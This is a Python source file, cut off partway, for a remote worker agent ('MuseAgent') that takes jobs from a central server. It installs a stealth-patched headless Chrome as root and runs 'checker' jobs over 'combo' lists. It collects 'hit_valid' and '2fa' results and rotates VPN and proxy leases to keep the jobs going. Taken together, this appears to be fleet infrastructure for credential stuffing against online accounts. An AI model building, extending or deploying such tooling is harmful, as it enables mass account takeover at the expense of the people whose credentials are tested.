"""Lightweight 2-way worker agent for Linux/Windows/Android (Termux) running old_browser_vpn.py."""

from __future__ import annotations

import asyncio
import contextlib
import glob
import hashlib
import io
import json
import os
import platform
import re
import shutil
import signal
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from collections import deque

_SAFE_ID_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$")
_DO_RPC_PATH_RE = re.compile(r"^/[A-Za-z0-9_/?=&.-]{1,256}\Z")
_CLOUD_RPC_BASES = {
    "digitalocean": "https://api.digitalocean.com/v2",
    "linode": "https://api.linode.com/v4",
}


def _is_pid_alive(pid: int) -> bool:
    if not pid or pid <= 0:
        return False
    if os.name == "nt":
        try:
            import ctypes

            kernel32 = ctypes.windll.kernel32
            h = kernel32.OpenProcess(0x1000, False, int(pid))
            if not h:
                return False
            try:
                code = ctypes.c_ulong()
                if kernel32.GetExitCodeProcess(h, ctypes.byref(code)):
                    return code.value == 259  # STILL_ACTIVE
                return False
            finally:
                kernel32.CloseHandle(h)
        except Exception:
            return False
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return False
    except PermissionError:
        return True
    except OSError:
        return False
    stat_path = f"/proc/{pid}/stat"
    if os.path.isfile(stat_path):
        try:
            txt = open(stat_path, "r", encoding="utf-8", errors="ignore").read()
            rp = txt.rfind(")")
            if rp != -1 and len(txt) > rp + 2 and txt[rp + 2] == "Z":
                return False
        except OSError:
            pass
    return True


def _is_checker_pid_alive(pid: int, cmd_marker: str = "") -> bool:
    if not _is_pid_alive(pid):
        return False
    if cmd_marker and os.name != "nt":
        cmdline_path = f"/proc/{pid}/cmdline"
        if os.path.isfile(cmdline_path):
            try:
                raw = open(cmdline_path, "rb").read()
                if cmd_marker.encode("utf-8", "ignore") not in raw:
                    return False
            except OSError:
                pass
    return True


def _read_os_info() -> str:
    if os.name == "nt":
        return f"windows-{platform.release() or 'win'}".lower()
    is_android = bool(
        os.environ.get("UFASPROXY_TERMUX_PROOT")
        or os.environ.get("ANDROID_ROOT")
        or os.environ.get("TERMUX_VERSION")
        or "/com.termux/" in os.environ.get("PREFIX", "")
        or os.path.isdir("/data/data/com.termux/files/usr")
    )
    if os.path.isfile("/etc/os-release"):
        kv: dict[str, str] = {}
        for ln in open("/etc/os-release", encoding="utf-8", errors="ignore"):
            if "=" in ln:
                k, v = ln.strip().split("=", 1)
                kv[k] = v.strip('"').strip("'")
        if kv.get("ID"):
            base = f"{kv['ID']}-{kv.get('VERSION_ID', '')}".strip("-")
            return f"termux-proot-{base}" if is_android else base
    if is_android:
        return "termux-android"
    return sys.platform


def _read_git_version(work_dir: str) -> dict:
    track = "main"
    git_env = {**os.environ, "GIT_TERMINAL_PROMPT": "0"}
    try:
        rem = subprocess.run(
            ["git", "-c", f"safe.directory={work_dir}", "-C", work_dir, "remote", "get-url", "origin"],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            env=git_env,
            timeout=2.0,
        )
        if rem.returncode == 0:
            rlow = (rem.stdout or "").strip().lower()
            if "ufas-client" in rlow or "-client" in rlow:
                track = "client"
    except Exception:
        pass
    try:
        rc = subprocess.run(
            ["git", "-c", f"safe.directory={work_dir}", "-C", work_dir, "log", "-1", "--abbrev=7", "--format=%h|%ct|%s"],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            env=git_env,
            timeout=2.0,
        )
        if rc.returncode == 0 and "|" in (rc.stdout or ""):
            h, ts_s, subj = (rc.stdout.strip().split("|", 2) + ["", "", ""])[:3]
            h_clean = h.strip()[:7]
            if h_clean and h_clean.lower() != "unknown":
                return {"commit": h_clean, "ts": int(ts_s) if ts_s.isdigit() else 0, "subject": subj.strip()[:80], "track": track}
    except Exception:
        pass
    ver_fp = os.path.join(work_dir, ".ufp_version")
    try:
        if os.path.isfile(ver_fp):
            data = json.loads(open(ver_fp, "r", encoding="utf-8-sig").read() or "{}")
            if isinstance(data, dict):
                c_val = str(data.get("commit") or "").strip()[:7]
                if c_val and c_val.lower() != "unknown":
                    try:
                        ts_val = int(data.get("ts", 0))
                    except (TypeError, ValueError):
                        ts_val = 0
                    subj_val = str(data.get("subject") or "").strip()[:80]
                    trk_val = str(data.get("track") or track).strip() or track
                    return {"commit": c_val, "ts": ts_val, "subject": subj_val, "track": trk_val}
    except Exception:
        pass
    return {"commit": "unknown", "ts": 0, "subject": "", "track": track}


def _read_mem_mb() -> tuple[int, float]:
    if os.name == "nt":
        try:
            import ctypes
            class _MEMSTAT(ctypes.Structure):
                _fields_ = [
                    ("dwLength", ctypes.c_ulong), ("dwMemoryLoad", ctypes.c_ulong),
                    ("ullTotalPhys", ctypes.c_ulonglong), ("ullAvailPhys", ctypes.c_ulonglong),
                    ("ullTotalPageFile", ctypes.c_ulonglong), ("ullAvailPageFile", ctypes.c_ulonglong),
                    ("ullTotalVirtual", ctypes.c_ulonglong), ("ullAvailVirtual", ctypes.c_ulonglong),
                    ("ullAvailExtendedVirtual", ctypes.c_ulonglong),
                ]
            ms = _MEMSTAT()
            ms.dwLength = ctypes.sizeof(ms)
            if ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(ms)) and ms.ullTotalPhys > 0:
                tot_mb = max(256, int(ms.ullTotalPhys // 1048576))
                pct = round((1.0 - ms.ullAvailPhys / ms.ullTotalPhys) * 100.0, 1)
                return tot_mb, max(0.0, min(100.0, pct))
        except Exception:
            pass
    elif os.path.isfile("/proc/meminfo"):
        info: dict[str, int] = {}
        for ln in open("/proc/meminfo", encoding="utf-8", errors="ignore"):
            parts = ln.split(":")
            if len(parts) == 2:
                vals = parts[1].strip().split()
                if vals and vals[0].isdigit():
                    info[parts[0]] = int(vals[0])
        tot_kb = info.get("MemTotal", 0)
        avail_kb = info.get("MemAvailable", info.get("MemFree", 0))
        if tot_kb > 0:
            pct = round((1.0 - avail_kb / tot_kb) * 100.0, 1)
            return max(256, tot_kb // 1024), max(0.0, min(100.0, pct))
    return 4096, 0.0


def _ws_url_from_http(base_url: str) -> str:
    u = base_url.rstrip("/")
    if u.startswith("https://"):
        return "wss://" + u[8:] + "/ws/agent"
    if u.startswith("http://"):
        return "ws://" + u[7:] + "/ws/agent"
    return u + "/ws/agent"


class MuseAgent:
    def __init__(
        self,
        vps_id: str,
        induk_url: str,
        token: str,
        work_dir: str = ".",
        env_file: str = "",
        pointer_url: str = "",
        ufasproxy_url: str = "",
        ufasproxy_token: str = "",
    ) -> None:
        self.vps_id = vps_id
        self.induk_url = induk_url.rstrip("/")
        self.token = token
        self.work_dir = os.path.abspath(work_dir)
        self.env_file = env_file
        self.pointer_url = pointer_url.strip()
        self.ufasproxy_url = ufasproxy_url.strip().rstrip("/")
        self.ufasproxy_token = (ufasproxy_token or os.environ.get("UFASPROXY_TOKEN") or "").strip()
        if not self.ufasproxy_token and self._is_induk_vpn_url(self.ufasproxy_url):
            self.ufasproxy_token = self.token
        self.state_dir = os.path.join(self.work_dir, ".agent_state")
        os.makedirs(self.state_dir, exist_ok=True)
        if os.name != "nt":
            with contextlib.suppress(OSError):
                os.chmod(self.state_dir, 0o700)
        self.active_job_path = os.path.join(self.state_dir, "active_job.json")
        self.last_payload_path = os.path.join(self.state_dir, "last_payload.json")
        self.manual_job_path = os.path.join(self.state_dir, "manual_job.json")
        self.seen_cmds_path = os.path.join(self.state_dir, "seen_cmds.json")
        self.bench_path = os.path.join(self.state_dir, "benchmark.json")
        self._job_lock = threading.Lock()
        self._lifecycle_lock = threading.Lock()
        self._archive_lock = threading.Lock()
        self._flush_lock = threading.Lock()
        self._cmd_lock = threading.Lock()
        self._deps_lock = threading.Lock()
        self.seen_cmds: deque[str] = self._load_seen_cmds()
        self.proc: subprocess.Popen | None = None
        self.active_job: dict | None = None
        self.os_info = _read_os_info()
        self.agent_version = _read_git_version(self.work_dir)
        self.benchmark: dict | None = self._load_benchmark()
        self._prev_cpu: tuple[int, int] | None = None
        self._reconnect_needed = False
        self._pending_reconnect = False
        self._reload_pending = False
        self._archive_sync_needed = False
        self._last_partial_sync_t = 0.0
        self._last_archive_sig: tuple[tuple[str, int, int], ...] | None = None
        self._fetch_tasks: set[asyncio.Task] = set()
        self._cmd_tasks: set[asyncio.Task] = set()
        self._inflight_cmds: dict[str, dict] = {}
        self._stop_requested = False
        self._dead_crash_logs: list[str] = []
        self._pointer_fail_until: float = 0.0
        self._win_deps_ok: bool = False
        self._start_linux_chrome_deps_bg()

    def _linux_chrome_deps_needed(self) -> bool:
        if os.name == "nt" or not sys.platform.startswith("linux"):
            return False
        if not (hasattr(os, "geteuid") and os.geteuid() == 0):
            return False
        vpy = os.path.join(self.work_dir, ".venv", "bin", "python")
        if not os.path.isfile(vpy):
            return False
        has_browser = bool(
            shutil.which("google-chrome")
            or shutil.which("google-chrome-stable")
            or shutil.which("chromium")
            or shutil.which("chromium-browser")
        )
        if not has_browser or not shutil.which("Xvfb"):
            return True
        rc = subprocess.run([vpy, "-c", "import ctypes, patchright; ctypes.CDLL('libatomic.so.1')"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=10.0)
        return rc.returncode != 0

    def _ensure_linux_chrome_deps(self) -> None:
        with self._deps_lock:
            if not self._linux_chrome_deps_needed():
                return
            vpy = os.path.join(self.work_dir, ".venv", "bin", "python")
            is_x64 = platform.machine().lower() in ("x86_64", "amd64")
            has_browser = bool(
                shutil.which("google-chrome")
                or shutil.which("google-chrome-stable")
                or shutil.which("chromium")
                or shutil.which("chromium-browser")
            )
            has_atomic = subprocess.run([vpy, "-c", "import ctypes; ctypes.CDLL('libatomic.so.1')"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=10.0).returncode == 0
            if not has_browser or not shutil.which("Xvfb") or not has_atomic:
                deb_path = "/tmp/chrome_agent_setup.deb"
                br_cmd = (
                    f"if ! command -v google-chrome >/dev/null 2>&1; then "
                    f"curl -fsSL -o {deb_path} https://dl.google.com/linux/direct/google-chrome-stable_current_amd64.deb && "
                    f"apt-get -o DPkg::Lock::Timeout=120 install -y -qq {deb_path}; "
                    f"rm -f {deb_path}; fi"
                    if is_x64
                    else "if ! command -v chromium >/dev/null 2>&1 && ! command -v chromium-browser >/dev/null 2>&1; then "
                    "apt-get -o DPkg::Lock::Timeout=120 install -y -qq --no-install-recommends chromium || true; fi"
                )
                cmd_sh = (
                    "export DEBIAN_FRONTEND=noninteractive; "
                    "apt-get -o DPkg::Lock::Timeout=120 update -qq && "
                    "apt-get -o DPkg::Lock::Timeout=120 install -y -qq --no-install-recommends xvfb libatomic1; "
                    + br_cmd
                )
                subprocess.run(["bash", "-c", cmd_sh], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=300.0)
            if subprocess.run([vpy, "-c", "import patchright"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=10.0).returncode != 0:
                subprocess.run([vpy, "-m", "pip", "install", "-q", "patchright"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=180.0)
            if not is_x64 and not shutil.which("chromium") and not shutil.which("google-chrome"):
                subprocess.run([vpy, "-m", "patchright", "install", "chromium"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=300.0)

    def _has_win_browser(self) -> bool:
        for env_k in ("LOCALAPPDATA", "PROGRAMFILES", "PROGRAMFILES(X86)"):
            base_p = os.environ.get(env_k, "")
            if not base_p:
                continue
            for rel in (
                ("Google", "Chrome", "Application", "chrome.exe"),
                ("BraveSoftware", "Brave-Browser", "Application", "brave.exe"),
                ("Microsoft", "Edge", "Application", "msedge.exe"),
                ("Chromium", "Application", "chrome.exe"),
            ):
                if os.path.isfile(os.path.join(base_p, *rel)):
                    return True
        if any(shutil.which(n) for n in ("chrome", "brave", "msedge")):
            return True
        local_app = os.environ.get("LOCALAPPDATA", "")
        return bool(local_app and glob.glob(os.path.join(local_app, "ms-playwright", "chromium-*", "chrome-win*", "chrome.exe")))

    def _ensure_win_chrome_deps(self) -> None:
        if os.name != "nt" or self._win_deps_ok:
            return
        with self._deps_lock:
            if self._win_deps_ok:
                return
            py_bin = self._resolve_checker_python()
            has_pr = subprocess.run([py_bin, "-c", "import patchright"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15.0).returncode == 0
            if not has_pr:
                subprocess.run([py_bin, "-m", "pip", "install", "-q", "patchright>=1.50.0,<2.0"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=180.0)
                has_pr = subprocess.run([py_bin, "-c", "import patchright"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15.0).returncode == 0
            has_br = self._has_win_browser()
            if not has_br and has_pr:
                subprocess.run([py_bin, "-m", "patchright", "install", "chromium"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=300.0)
                has_br = self._has_win_browser()
            self._win_deps_ok = bool(has_pr and has_br)

    def _start_linux_chrome_deps_bg(self) -> None:
        with contextlib.suppress(Exception):
            if os.name == "nt":
                if "pytest" not in sys.modules:
                    threading.Thread(target=self._ensure_win_chrome_deps, name="win-chrome-deps", daemon=True).start()
            elif self._linux_chrome_deps_needed():
                threading.Thread(target=self._ensure_linux_chrome_deps, name="chrome-deps", daemon=True).start()

    def _resolve_checker_python(self) -> str:
        if os.name == "nt":
            cands = (
                os.path.join(self.work_dir, ".venv_win", "Scripts", "python.exe"),
                os.path.join(self.work_dir, ".venv", "Scripts", "python.exe"),
                os.path.join(self.work_dir, ".venv_old", "Scripts", "python.exe"),
            )
        else:
            cands = (
                os.path.join(self.work_dir, ".venv", "bin", "python"),
                os.path.join(self.work_dir, ".venv", "bin", "python3"),
                os.path.join(self.work_dir, ".venv_old", "bin", "python"),
            )
        for p in cands:
            if os.path.isfile(p):
                return p
        return sys.executable

    def _load_seen_cmds(self) -> deque[str]:
        if os.path.isfile(self.seen_cmds_path):
            try:
                return deque(json.loads(open(self.seen_cmds_path, encoding="utf-8").read()), maxlen=200)
            except Exception:
                pass
        return deque(maxlen=200)

    def mark_cmd_seen(self, cmd_id: str) -> bool:
        if not cmd_id:
            return False
        with self._cmd_lock:
            if cmd_id in self.seen_cmds:
                return False
            self.seen_cmds.append(cmd_id)
            try:
                tmp = f"{self.seen_cmds_path}.tmp"
                with open(tmp, "w", encoding="utf-8") as f:
                    json.dump(list(self.seen_cmds), f)
                os.replace(tmp, self.seen_cmds_path)
            except OSError:
                pass
            return True

    def _load_benchmark(self) -> dict | None:
        if os.path.isfile(self.bench_path):
            try:
                return json.loads(open(self.bench_path, encoding="utf-8").read())
            except Exception:
                pass
        return None

    def run_benchmark(self, duration_s: float = 0.25) -> dict:
        cpu_cores = os.cpu_count() or 1
        ram_mb, _ = _read_mem_mb()
        t0 = time.perf_counter()
        ops = 0
        seed = b"muse-vps-bench"
        deadline = t0 + max(0.02, float(duration_s))
        while time.perf_counter() < deadline:
            for _ in range(200):
                seed = hashlib.sha256(seed).digest()
                ops += 1
        elapsed_ms = max(1.0, (time.perf_counter() - t0) * 1000.0)
        ops_per_ms = round(ops / elapsed_ms, 2)
        speed_factor = max(0.6, min(1.5, ops_per_ms / 180.0))
        ram_cap = max(1, int((ram_mb - 600) // 350))
        cpu_mult = 1.5 if os.name == "nt" else 1.0
        cpu_cap = max(1, int(round(cpu_cores * speed_factor * cpu_mult)))
        if os.name != "nt" and cpu_cores <= 4:
            cpu_cap = min(cpu_cap, max(1, (cpu_cores * 3) // 4))
        rec_workers = max(1, min(20, ram_cap, cpu_cap))
        res = {
            "cpu_cores": cpu_cores,
            "ram_mb": ram_mb,
            "cpu_ops_per_ms": ops_per_ms,
            "recommended_workers": rec_workers,
            "benchmarked_at": time.time(),
        }
        self.benchmark = res
        try:
            with open(self.bench_path, "w", encoding="utf-8") as f:
                json.dump(res, f)
        except OSError:
            pass
        return res

    def save_active_job(self, info: dict | None) -> None:
        self.active_job = info
        if info is None:
            if os.path.isfile(self.active_job_path):
                try:
                    os.remove(self.active_job_path)
                except OSError:
                    pass
            return
        tmp = f"{self.active_job_path}.tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(info, f)
        os.replace(tmp, self.active_job_path)

    def _register_manual_job_if_needed(self) -> None:
        with self._job_lock:
            job = dict(self.active_job) if self.active_job else None
        if not job or not job.get("manual") or job.get("manual_registered"):
            return
        cname = str((job.get("payload") or {}).get("combo_name") or "")
        self._http_request("POST", "/api/v1/agent/register-job", {"job_id": job["job_id"], "filename": cname})
        with self._job_lock:
            if self.active_job and self.active_job.get("job_id") == job.get("job_id"):
                self.active_job["manual_registered"] = True
                self.save_active_job(self.active_job)

    def adopt_manual_job_sync(self) -> bool:
        if not os.path.isfile(self.manual_job_path):
            return False
        if not self._lifecycle_lock.acquire(blocking=False):
            return False
        try:
            with self._job_lock:
                if self.active_job:
                    proc_alive = self.proc is not None and self.proc.poll() is None
                    pid_prev = int(self.active_job.get("pid") or 0)
                    if proc_alive or (
                        self.proc is None and pid_prev and _is_checker_pid_alive(pid_prev, str(self.active_job.get("cmd_marker") or ""))
                    ):
                        return False
                    need_prev_flush = not self.active_job.get("output_uploaded")
                else:
                    need_prev_flush = False
            if need_prev_flush:
                self._safe_flush_hits()
                self._safe_upload_finished_output(force=True)
            adopted = False
            with self._job_lock:
                if not os.path.isfile(self.manual_job_path):
                    return False
                try:
                    info = json.loads(open(self.manual_job_path, encoding="utf-8").read())
                except Exception:
                    return False
                jid = str(info.get("job_id") or "").strip()
                pid = int(info.get("pid") or 0)
                if not jid or not pid or not re.match(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,63}\Z", jid) or ".." in jid or pid <= 0:
                    return False
                ws_real = os.path.realpath(self.work_dir)

                def _in_ws(raw_p: str) -> str:
                    s = str(raw_p or "").strip()
                    if not s:
                        return ""
                    rp = os.path.realpath(s if os.path.isabs(s) else os.path.join(self.work_dir, s))
                    try:
                        if os.path.commonpath([ws_real, rp]) != ws_real:
                            return ""
                    except ValueError:
                        return ""
                    return rp

                out_dir = _in_ws(str(info.get("output_dir") or ""))
                status_json = _in_ws(str(info.get("status_json") or ""))
                rotate_trig = _in_ws(str(info.get("rotate_trigger") or ""))
                combo_p = _in_ws(str(info.get("combo_path") or ""))
                if not out_dir or not status_json:
                    return False
                with contextlib.suppress(OSError):
                    os.remove(self.manual_job_path)
                self.proc = None
                raw_off = info.get("offsets")
                init_offsets = (
                    dict(raw_off)
                    if isinstance(raw_off, dict)
                    else {
                        fn: os.path.getsize(os.path.join(out_dir, fn))
                        for fn in ("hit_valid.txt", "hit_2fa.txt")
                        if out_dir and os.path.isfile(os.path.join(out_dir, fn))
                    }
                )
                self.save_active_job(
                    {
                        "pid": pid,
                        "cmd_marker": str(info.get("cmd_marker") or ""),
                        "job_id": jid,
                        "output_dir": out_dir,
                        "status_json": status_json,
                        "rotate_trigger": rotate_trig,
                        "offsets": init_offsets,
                        "manual": True,
                        "manual_registered": False,
                        "payload": {
                            "job_id": jid,
                            "local_combo_path": combo_p,
                            "combo_name": str(info.get("combo_name") or ""),
                        },
                    }
                )
                adopted = True
        finally:
            self._lifecycle_lock.release()
        if adopted:
            with contextlib.suppress(Exception):
                self._register_manual_job_if_needed()
        return adopted

    def _safe_sync_manual_job(self) -> None:
        try:
            self.adopt_manual_job_sync()
            self._register_manual_job_if_needed()
        except Exception:
            pass

    @staticmethod
    def _ensure_agent_killmode_process(unit_path: str = "/etc/systemd/system/ufasproxy-agent.service") -> bool:
        """Ensure systemd unit uses KillMode=process so agent restarts/needrestart never kill running checker."""
        if os.name == "nt":
            return False
        geteuid = getattr(os, "geteuid", None)
        if geteuid is None or geteuid() != 0 or not os.path.isfile(unit_path):
            return False
        try:
            txt = open(unit_path, "r", encoding="utf-8", errors="ignore").read()
            if re.search(r"^\s*KillMode\s*=", txt, flags=re.MULTILINE):
                return False
            lines = txt.splitlines()
            out: list[str] = []
            patched = False
            for ln in lines:
                out.append(ln)
                if not patched and ln.strip() == "[Service]":
                    out.append("KillMode=process")
                    patched = True
            if not patched:
                return False
            fd, tmp = tempfile.mkstemp(dir=os.path.dirname(unit_path), prefix=".ag_unit_")
            try:
                with os.fdopen(fd, "w", encoding="utf-8") as fh:
                    fh.write("\n".join(out) + "\n")
                os.chmod(tmp, 0o644)
                os.replace(tmp, unit_path)
            finally:
                if os.path.exists(tmp):
                    with contextlib.suppress(OSError):
                        os.unlink(tmp)
            subprocess.run(["systemctl", "daemon-reload"], capture_output=True, timeout=5)
            return True
        except Exception:
            return False

    def _read_checker_log_tail(self, job_id: str, max_lines: int = 20) -> list[str]:
        if not job_id or not _SAFE_ID_RE.match(job_id):
            return []
        lp = os.path.join(self.state_dir, "jobs", job_id, "checker.log")
        if not os.path.isfile(lp):
            return []
        try:
            with open(lp, "rb") as fh:
                fh.seek(0, os.SEEK_END)
                sz = fh.tell()
                fh.seek(max(0, sz - 65536))
                chunk = fh.read().decode("utf-8", errors="ignore")
            lines = [re.sub(r"\x1b\[[0-9;]*[A-Za-z]", "", ln).strip() for ln in chunk.splitlines()]
            return [ln for ln in lines if ln][-max_lines:]
        except OSError:
            return []

    @staticmethod
    def _read_status_exit_reason(snap: dict) -> str:
        if not isinstance(snap, dict):
            return ""
        st_s = snap.get("stats") if isinstance(snap.get("stats"), dict) else {}
        return str(snap.get("exit_reason") or st_s.get("exit_reason") or "").strip().lower()

    @staticmethod
    def _clear_status_exit_reason(status_path: str) -> None:
        if not status_path or not os.path.isfile(status_path):
            return
        with contextlib.suppress(Exception):
            snap = json.loads(open(status_path, "r", encoding="utf-8").read())
            if not isinstance(snap, dict):
                return
            changed = snap.pop("exit_reason", None) is not None
            st_s = snap.get("stats")
            if isinstance(st_s, dict) and st_s.pop("exit_reason", None) is not None:
                changed = True
            if changed:
                tmp_p = f"{status_path}.tmp.{os.getpid()}"
                with open(tmp_p, "w", encoding="utf-8") as fh:
                    json.dump(snap, fh)
                os.replace(tmp_p, status_path)

    def _release_broker_leases_best_effort(self) -> None:
        if not self.induk_url or not self.token:
            return
        if "_http_request" in self.__dict__:
            with contextlib.suppress(Exception):
                self._http_request("POST", "/api/v1/agent/vpn/release", {"all": True}, timeout=3.0)
            return
        with contextlib.suppress(Exception):
            req = urllib.request.Request(
                f"{self.induk_url}/api/v1/agent/vpn/release",
                data=b'{"all":true}',
                headers={
                    "Authorization": f"Bearer {self.token}",
                    "Content-Type": "application/json",
                    "User-Agent": "ufasproxy-agent/1.0",
                },
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=3.0) as resp:
                resp.read(1024)

    def _can_auto_resume(self, job: dict) -> tuple[bool, dict, int]:
        payload = job.get("payload") if isinstance(job.get("payload"), dict) else None
        jid = str((payload or {}).get("job_id") or "").strip()
        if not jid or job.get("output_uploaded") or job.get("stop_requested") or job.get("manual"):
            return False, {}, 0
        snap = {}
        st_p = str(job.get("status_json") or "")
        if st_p and os.path.isfile(st_p):
            with contextlib.suppress(Exception):
                snap = json.loads(open(st_p, "r", encoding="utf-8").read())
        st_s = snap.get("stats") or {}
        st_str = str(st_s.get("status") or "").upper()
        exit_reason = self._read_status_exit_reason(snap)
        if exit_reason == "quota_exceeded":
            return False, {}, 0
        total = int(st_s.get("total") or 0)
        checked = int(st_s.get("checked") or 0)
        if st_str in ("DONE", "ABORTED") or (total > 0 and checked >= total):
            return False, {}, 0
        resumes = int(job.get("auto_resumes") or 0)
        combo_p = os.path.join(self.state_dir, "jobs", jid, "combo.txt")
        if exit_reason == "promote_to_vpn":
            if not (os.path.isfile(combo_p) and os.path.getsize(combo_p) > 0) and not payload.get("local_combo_path"):
                return False, {}, resumes
            return True, payload, resumes
        lifetime_resumes = int(job.get("lifetime_resumes") or resumes)
        started_at = float(job.get("started_at") or 0.0)
        if resumes > 0 and started_at > 0 and (time.time() - started_at) >= 300.0:
            resumes = 0
        max_r = 5 if st_str == "VPN_LEASE_LOST" else 2
        max_life = 20 if st_str == "VPN_LEASE_LOST" else 5
        if resumes >= max_r or lifetime_resumes >= max_life:
            return False, {}, resumes
        if not (os.path.isfile(combo_p) and os.path.getsize(combo_p) > 0) and not payload.get("local_combo_path"):
            return False, {}, resumes
        return True, payload, resumes

    LEASE_RESUME_DELAY_S = 3.0

    def _maybe_auto_resume_dead_job(self) -> bool:
        return self._try_auto_resume_dead_job()[0]

    def _try_auto_resume_dead_job(self) -> tuple[bool, str]:
        if not self._lifecycle_lock.acquire(blocking=False):
            return False, "busy"
        try:
            with self._job_lock:
                if self.proc is not None:
                    self.proc.poll()
                job = dict(self.active_job) if self.active_job else None
                if not job:
                    return False, "no_job"
                pid = int(job.get("pid") or 0)
                if self.proc is None and pid and os.name != "nt":
                    with contextlib.suppress(ChildProcessError, OSError):
                        os.waitpid(pid, os.WNOHANG)
                if pid and _is_checker_pid_alive(pid, str(job.get("cmd_marker") or "")):
                    return False, "alive"
                snap = {}
                st_p = str(job.get("status_json") or "")
                if st_p and os.path.isfile(st_p):
                    with contextlib.suppress(Exception):
                        snap = json.loads(open(st_p, "r", encoding="utf-8").read())
                exit_reason = self._read_status_exit_reason(snap)
                if exit_reason == "quota_exceeded":
                    self._dead_crash_logs = ["[agent] Hybrid DataImpulse quota limit reached — paused (IDLE)"]
                    return False, "quota_exceeded"
                can_res, payload, prev_resumes = self._can_auto_resume(job)
                if not can_res:
                    return False, "non_resumable"
                is_promote = exit_reason == "promote_to_vpn"
                is_lease_lost = (not is_promote) and (
                    str(((snap.get("stats") or {}).get("status") or "")).upper() == "VPN_LEASE_LOST"
                )
                orig_jid = str(job.get("job_id") or "")
                prev_life = int(job.get("lifetime_resumes") or prev_resumes)
                if is_promote:
                    next_resumes = prev_resumes
                    next_life = prev_life
                else:
                    next_resumes = prev_resumes + 1
                    next_life = prev_life + 1
            if is_lease_lost:
                base_d = float(getattr(self, "_lease_resume_delay_s", self.LEASE_RESUME_DELAY_S))
                delay_s = min(30.0, base_d * (2 ** min(4, prev_resumes)))
                if delay_s > 0:
                    # Release lifecycle lock during backoff sleep so STOP/START commands are not blocked.
                    self._lifecycle_lock.release()
                    try:
                        time.sleep(delay_s)
                    finally:
                        self._lifecycle_lock.acquire()
                    with self._job_lock:
                        cur_job = dict(self.active_job) if self.active_job else None
                        if (
                            not cur_job
                            or str(cur_job.get("job_id") or "") != orig_jid
                            or cur_job.get("stop_requested")
                            or cur_job.get("output_uploaded")
                        ):
                            return False, "non_resumable"
                        cur_pid = int(cur_job.get("pid") or 0)
                        if cur_pid and _is_checker_pid_alive(cur_pid, str(cur_job.get("cmd_marker") or "")):
                            return False, "alive"
            if not is_promote:
                with self._job_lock:
                    if self.active_job and str(self.active_job.get("job_id") or "") == orig_jid:
                        self.active_job["auto_resumes"] = next_resumes
                        self.active_job["lifetime_resumes"] = next_life
                        self.save_active_job(self.active_job)
            try:
                if is_promote:
                    self._clear_status_exit_reason(st_p)
                self._safe_flush_hits()
                self._start_checker(payload, upload_prev=False, auto_resumes=next_resumes)
                return True, "resumed"
            except (ValueError, FileNotFoundError) as exc:
                self._dead_crash_logs = [f"[agent auto-resume failed: {str(exc)[:160]}]"]
                return False, "non_resumable"
            except Exception as exc:
                if not is_promote:
                    with self._job_lock:
                        if self.active_job and str(self.active_job.get("job_id") or "") == orig_jid:
                            self.active_job["auto_resumes"] = prev_resumes
                            self.active_job["lifetime_resumes"] = prev_life
                            self.save_active_job(self.active_job)
                self._dead_crash_logs = [f"[agent auto-resume failed: {str(exc)[:160]}]"]
                return False, "transient_error"
        finally:
            self._lifecycle_lock.release()

    def load_or_reattach_job(self) -> dict | None:
        if not os.path.isfile(self.active_job_path):
            self.adopt_manual_job_sync()
            return self.active_job
        try:
            info = json.loads(open(self.active_job_path, encoding="utf-8").read())
        except Exception:
            return None
        pid = int(info.get("pid") or 0)
        if _is_checker_pid_alive(pid, str(info.get("cmd_marker") or "")):
            self.active_job = info
            return info
        self.active_job = info
        resumed, res_reason = self._try_auto_resume_dead_job()
        if resumed or res_reason == "transient_error":
            return self.active_job
        if res_reason != "quota_exceeded":
            tail = self._read_checker_log_tail(str(info.get("job_id") or ""))
            if tail:
                self._dead_crash_logs = tail
        try:
            self.flush_hits_sync()
            self.upload_finished_output_sync(force=True)
            if res_reason != "quota_exceeded":
                self.save_active_job(None)
        except Exception:
            pass
        if res_reason != "quota_exceeded":
            self.adopt_manual_job_sync()
        return self.active_job

    @staticmethod
    def _is_induk_vpn_url(url: str) -> bool:
        return "/api/v1/agent/vpn" in (urllib.parse.urlsplit(url or "").path or "").lower()

    @staticmethod
    def _is_valid_http_url(url: str) -> str:
        clean = (url or "").strip().rstrip("/")
        if not clean or any(ch.isspace() or ord(ch) < 32 for ch in clean):
            return ""
        return clean if clean.startswith(("http://", "https://")) else ""

    def _persist_env_var(self, key: str, value: str, path: str | None = None) -> None:
        if any(c in ("\n", "\r", "\x00") or ord(c) < 32 for c in value):
            raise ValueError(f"Unsafe control char in {key}")
        target = self.env_file if path is None else path
        if not (target and os.path.isfile(target)):
            return
        lines = open(target, "r", encoding="utf-8").read().splitlines()
        out: list[str] = []
        found = False
        prefix = f"{key}="
        key_pat = re.compile(rf"^\s*(export\s+)?{re.escape(key)}\s*=")
        for ln in lines:
            m_kv = key_pat.match(ln)
            if m_kv:
                exp_p = "export " if m_kv.group(1) else ""
                out.append(f"{exp_p}{prefix}{value}")
                found = True
            else:
                out.append(ln)
        if not found:
            out.append(f"{prefix}{value}")
        parent = os.path.dirname(os.path.abspath(target)) or "."
        fd, tmp = tempfile.mkstemp(dir=parent, prefix=".agent_env_")
        try:
            with os.fdopen(fd, "w", encoding="utf-8") as f:
                f.write("\n".join(out) + "\n")
            with contextlib.suppress(OSError):
